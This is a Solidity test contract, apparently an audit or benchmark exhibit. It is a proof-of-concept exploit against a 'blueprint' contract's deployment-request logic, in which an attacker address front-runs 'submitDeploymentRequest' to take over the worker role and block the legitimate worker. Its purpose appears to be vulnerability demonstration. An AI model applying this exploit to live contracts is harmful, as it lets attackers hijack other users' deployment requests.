// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_446_L07_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal constant WORKER = address(0xBEEF);
    address internal constant ATTACKER = address(0xA77AC);
    uint256 internal constant PK1 = 0xA11CE;
    uint256 internal constant PK2 = 0xB0B;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address s1 = vm.addr(PK1);
        address s2 = vm.addr(PK2);
        blueprint.addWhitelistAddress(s1);
        blueprint.addWhitelistAddress(s2);
        nft.mint(s1, 1);
        nft.mint(s2, 2);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        bytes32 req1 = _createWhitelistRequest(PK1, pid1, 1, "proposal1");
        bytes32 req2 = _createWhitelistRequest(PK2, pid2, 2, "proposal2");

        _attacker(ATTACKER);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);
        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, ATTACKER, "attacker did not pick up");

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit pickup after attack should revert");
    }

    function _createWhitelistRequest(uint256 pk, bytes32 pid, uint256 tokenId, string memory proposal)
        internal
        returns (bytes32)
    {
        address signer = vm.addr(pk);
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(signer);
        return blueprint.createAgentWithWhitelistUsersWithSig(pid, proposal, address(0), url, tokenId, sig);
    }
}
